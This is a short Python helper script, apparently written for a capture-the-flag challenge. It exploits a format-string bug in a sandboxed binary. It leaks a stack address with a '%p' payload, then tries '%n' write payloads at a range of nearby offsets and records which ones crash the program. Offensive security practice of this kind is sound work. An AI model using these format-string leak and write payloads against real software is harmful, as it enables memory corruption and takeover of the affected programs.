#!/usr/bin/env python3
import os
import re
import struct
import subprocess
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "../.."))
RUNNER = "./solve/attempt-codex-01/run_remote_level2.py"
TMP = "./solve/attempt-codex-01/offset_payload.bin"

def run_payload(payload: bytes):
    with open(os.path.join(ROOT, TMP), "wb") as f:
        f.write(payload)
    p = subprocess.run(
        ["/Users/jeromequeck/CTF/sandbox/box", ".", RUNNER, "@" + TMP],
        cwd=ROOT,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        timeout=15,
    )
    return p.returncode, p.stdout.decode("latin-1", "replace")

rc, out = run_payload(b"%145$p")
m = re.search(r"0x[0-9a-f]+", out)
if not m:
    print(out)
    raise SystemExit("no argv leak")
argv = int(m.group(0), 16)
print(f"argv={argv:#x}")

for off in range(-0x700, 0x101, 8):
    target = argv + off
    if any(b in struct.pack("<Q", target)[:6] for b in (0x00, 0x0a, 0x0d)):
        continue
    payload = struct.pack("<Q", target)[:6] + b"AA%8$n"
    rc, out = run_payload(payload)
    crashed = "Segmentation fault" in out or rc != 0
    if crashed:
        print(f"crash off={off:#x} target={target:#x} rc={rc}")
